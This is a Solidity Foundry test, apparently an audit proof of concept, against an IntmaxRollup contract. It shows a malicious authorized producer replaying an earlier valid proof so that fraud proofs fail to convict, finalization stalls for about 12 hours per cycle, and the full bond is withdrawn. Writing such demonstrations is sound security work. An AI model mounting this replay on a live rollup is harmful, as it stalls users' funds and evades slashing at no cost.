// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {IntmaxRollup} from "../src/IntmaxRollup.sol";
import {BlobKZGVerifierExt} from "../src/BlobKZGVerifier.sol";
import {IPinnedMleVerifierV2} from "../src/IPinnedMleVerifierV2.sol";
import {TestProofDaVerifier} from "./helpers/ProofDaTestHelper.sol";
import {MockPinnedMleVerifierV2} from "./helpers/MockPinnedMleVerifierV2.sol";

/// @dev Mirrors `PinnedMleVerifierV2.compactFraudVerdictBody` (lines 190-192) exactly:
///      when `compactProof` is a cryptographically valid proof (passes `verifyCompactWithConfig`),
///      `fraudVerdictCompact` returns `ENCODED_VALID` (1) if its public inputs match
///      `expectedPiHash` and `ENCODED_PI_MISMATCH` (4) otherwise — NEVER `ENCODED_INVALID` (0).
contract ReplayedProofFraudSemanticsVerifier is IPinnedMleVerifierV2 {
    error MockMleWrongChain(uint256 actualChainId, uint256 allowedChainId);
    error MockMleVerificationRejected();

    uint8 internal constant MLE_INVALID = 0;
    uint8 internal constant MLE_VALID = 1;
    uint8 internal constant MLE_UNEVALUABLE = 2;
    uint8 internal constant MLE_PI_MISMATCH = 4;

    uint256 public immutable override allowedChainId;

    constructor(uint256 allowedChainId_) {
        allowedChainId = allowedChainId_;
    }

    function core() external view override returns (address) {
        return address(this);
    }

    function verifyCompactPublicInputs(bytes calldata compactProof)
        external
        view
        override
        returns (uint256[] memory publicInputs)
    {
        if (block.chainid != allowedChainId) {
            revert MockMleWrongChain(block.chainid, allowedChainId);
        }
        publicInputs = abi.decode(compactProof, (uint256[]));
        if (keccak256(abi.encode(publicInputs)) != keccak256(compactProof)) {
            revert MockMleVerificationRejected();
        }
    }

    function fraudVerdictCompact(bytes calldata compactProof, bytes32 expectedPiHash)
        external
        view
        override
        returns (uint8)
    {
        if (block.chainid != allowedChainId) return MLE_UNEVALUABLE;
        uint256[] memory pis = abi.decode(compactProof, (uint256[]));
        if (pis.length != 8) return MLE_PI_MISMATCH;
        uint256 h = uint256(expectedPiHash);
        for (uint256 i = 0; i < 8; i++) {
            if (pis[i] != ((h >> (224 - i * 32)) & 0xFFFFFFFF)) {
                return MLE_PI_MISMATCH;
            }
        }
        return MLE_VALID;
    }
}

/// @title FraudProofEvasionReplayedValidProofTest
/// @notice Demonstrates that a malicious authorized block producer can post an unfinalizable
///         batch carrying any previously finalized valid compact proof in its blob, completely
///         evading `fraudProof` conviction and bond forfeiture, stalling finalization for 3,600
///         L1 blocks (~12h) per cycle and repeating indefinitely with zero bond loss.
contract FraudProofEvasionReplayedValidProofTest is Test {
    IntmaxRollup public rollup;
    ReplayedProofFraudSemanticsVerifier public validityVerifier;
    TestProofDaVerifier public kzg;

    address public honestProducer = makeAddr("honestProducer");
    address public maliciousProducer = makeAddr("maliciousProducer");
    address public challenger = makeAddr("challenger");
    address public fraudTreasury = makeAddr("fraudTreasury");

    uint256 internal constant BASE_STAKE = 1 ether;
    uint256 internal constant POST_STAKE = 0.1 ether;
    uint256 internal constant FINALIZE_DEADLINE_BLOCKS = 3600;

    function setUp() public {
        validityVerifier = new ReplayedProofFraudSemanticsVerifier(block.chainid);
        MockPinnedMleVerifierV2 withdrawalVerifier = new MockPinnedMleVerifierV2(block.chainid);
        rollup = new IntmaxRollup(
            fraudTreasury,
            validityVerifier,
            withdrawalVerifier,
            bytes32(uint256(0x1111)), // non-zero genesis root
            BASE_STAKE,
            POST_STAKE
        );
        kzg = new TestProofDaVerifier();
        rollup.setKzgVerifier(BlobKZGVerifierExt(address(kzg)));
        rollup.setBlockProducer(honestProducer, true);
        rollup.setBlockProducer(maliciousProducer, true);

        vm.deal(honestProducer, 10 ether);
        vm.deal(maliciousProducer, 10 ether);
        vm.deal(challenger, 10 ether);
    }

    function _piLimbs(bytes32 piHash) internal pure returns (bytes memory) {
        uint256[] memory pis = new uint256[](8);
        uint256 h = uint256(piHash);
        for (uint256 i = 0; i < 8; i++) {
            pis[i] = (h >> (224 - i * 32)) & 0xFFFFFFFF;
        }
        return abi.encode(pis);
    }

    function _computePIHash(IntmaxRollup.ValidityPublicInputs memory pis) internal pure returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                pis.initialBlockNumber,
                pis.initialBlockChain,
                pis.initialExtCommitment,
                pis.finalBlockNumber,
                pis.finalBlockChain,
                pis.finalExtCommitment,
                pis.prover
            )
        );
    }

    function _postBatch(
        address producer,
        uint32 channelId,
        uint32 keyId,
        bytes32 txTreeRoot,
        bytes memory proofBytes,
        bytes32 stateRoot
    ) internal returns (uint256 submissionId) {
        IntmaxRollup.SubBlock[] memory batch = new IntmaxRollup.SubBlock[](1);
        uint32[] memory keyIds = new uint32[](1);
        keyIds[0] = keyId;
        batch[0] = IntmaxRollup.SubBlock({
            channelId: channelId,
            timestamp: uint64(block.timestamp),
            txTreeRoot: txTreeRoot,
            keyIds: keyIds
        });

        submissionId = rollup.nextSubmissionId();
        bytes32 pin = rollup.pendingChainsPin();
        uint64 headBn = rollup.blockNumber();
        bytes32 headHash = rollup.blockHashChain();

        vm.prank(producer);
        rollup.postBlockAndSubmitGuarded{value: BASE_STAKE + POST_STAKE}(
            batch,
            keccak256(proofBytes),
            uint32(proofBytes.length),
            stateRoot,
            pin,
            headBn,
            headHash
        );

        rollup.attestProofData(submissionId, proofBytes, "");
    }

    function test_maliciousProducerEvadesFraudProofByReplayingPriorValidProof() public {
        // 1. Honest producer posts and finalizes submission 0 (block 1).
        bytes32 root0 = keccak256("finalized_root_1");
        IntmaxRollup.SubBlock[] memory batch0 = new IntmaxRollup.SubBlock[](1);
        uint32[] memory emptyKeys = new uint32[](0);
        batch0[0] = IntmaxRollup.SubBlock({
            channelId: 1,
            timestamp: 100,
            txTreeRoot: bytes32(0),
            keyIds: emptyKeys
        });

        bytes32 blockHash1 = keccak256(
            abi.encodePacked(bytes32(0), uint32(1), uint64(100), bytes32(0), bytes32(0), bytes32(0))
        );
        IntmaxRollup.ValidityPublicInputs memory pis0 = IntmaxRollup.ValidityPublicInputs({
            initialBlockNumber: 0,
            initialBlockChain: bytes32(0),
            initialExtCommitment: rollup.latestFinalizedStateRoot(),
            finalBlockNumber: 1,
            finalBlockChain: blockHash1,
            finalExtCommitment: root0,
            prover: honestProducer
        });
        bytes memory validProof0 = _piLimbs(_computePIHash(pis0));

        bytes32 pin0 = rollup.pendingChainsPin();
        vm.prank(honestProducer);
        rollup.postBlockAndSubmitGuarded{value: BASE_STAKE + POST_STAKE}(
            batch0,
            keccak256(validProof0),
            uint32(validProof0.length),
            root0,
            pin0,
            0,
            bytes32(0)
        );
        rollup.attestProofData(0, validProof0, "");
        assertTrue(rollup.finalize(0, root0, pis0, validProof0), "submission 0 finalizes");
        assertEq(rollup.latestFinalizedBlockNumber(), 1);
        assertEq(rollup.latestFinalizedStateRoot(), root0);

        // 2. Malicious authorized producer posts submission 1 (block 2) with an unprovable
        //    signed sub-block (bogus txTreeRoot, no N-of-N Falcon signature), arbitrary stateRoot,
        //    and REPLAYS `validProof0` as the blob payload.
        bytes32 bogusRoot = keccak256("unprovable_bogus_root");
        uint256 sub1 = _postBatch(
            maliciousProducer,
            1,
            1, // non-zero signer -> unprovable without N-of-N Falcon sig
            keccak256("forged_tx_tree_root"),
            validProof0, // REPLAYED VALID PROOF FROM SUBMISSION 0
            bogusRoot
        );
        assertEq(sub1, 1);

        (uint96 bondBefore, uint48 postedBefore, uint48 releasedBefore) = rollup.bonds(maliciousProducer);
        assertEq(bondBefore, BASE_STAKE + POST_STAKE);
        assertEq(postedBefore, 1);
        assertEq(releasedBefore, 0);

        // 3. Submission 1 CANNOT be finalized (even with matching block-2 PIs).
        IntmaxRollup.ValidityPublicInputs memory pis1 = IntmaxRollup.ValidityPublicInputs({
            initialBlockNumber: 1,
            initialBlockChain: rollup.blockHashChainAt(1),
            initialExtCommitment: root0,
            finalBlockNumber: 2,
            finalBlockChain: rollup.blockHashChainAt(2),
            finalExtCommitment: bogusRoot,
            prover: maliciousProducer
        });
        assertFalse(rollup.finalize(1, bogusRoot, pis1, validProof0), "submission 1 cannot finalize");

        // 4. Challenger attempts `fraudProof(1, ...)` with validProof0 before the 3,600-block timeout.
        //    Because `validProof0` passes `core.verifyCompactWithConfig` and returns
        //    `ENCODED_PI_MISMATCH` (4), `_verifyFraud` returns `false` — NO CONVICTION!
        vm.prank(challenger);
        bool convicted = rollup.fraudProof(1, bogusRoot, pis1, validProof0);
        assertFalse(convicted, "fraudProof fails to convict replayed valid proof");
        assertEq(rollup.nextSubmissionId(), 2, "malicious submission remains stuck on-chain");
        assertEq(rollup.pendingWithdrawals(challenger), 0, "no reporter reward");
        assertEq(rollup.pendingWithdrawals(fraudTreasury), 0, "no treasury forfeiture");

        // 5. Rollup remains stuck for 3,600 L1 blocks (~12 hours). Only timeout removal can clear it,
        //    and timeout removal forfeits ZERO bond!
        vm.roll(block.number + FINALIZE_DEADLINE_BLOCKS + 1);
        vm.prank(challenger);
        bool removedByTimeout = rollup.fraudProof(1, bytes32(0), pis1, "");
        assertTrue(removedByTimeout, "removed only after 3,600-block timeout");
        assertEq(rollup.nextSubmissionId(), 1);

        // 6. Malicious producer's ENTIRE bond is untouched and 100% withdrawable (zero slashing),
        //    allowing indefinite 12-hour stall cycles at zero bond loss.
        (uint96 bondAfter, uint48 postedAfter, uint48 releasedAfter) = rollup.bonds(maliciousProducer);
        assertEq(bondAfter, BASE_STAKE + POST_STAKE, "zero bond forfeited");
        assertEq(postedAfter, 0);
        assertEq(releasedAfter, 0);

        uint256 ethBefore = maliciousProducer.balance;
        vm.prank(maliciousProducer);
        rollup.withdrawBond(BASE_STAKE + POST_STAKE);
        assertEq(maliciousProducer.balance, ethBefore + BASE_STAKE + POST_STAKE, "full bond recovered");
    }
}
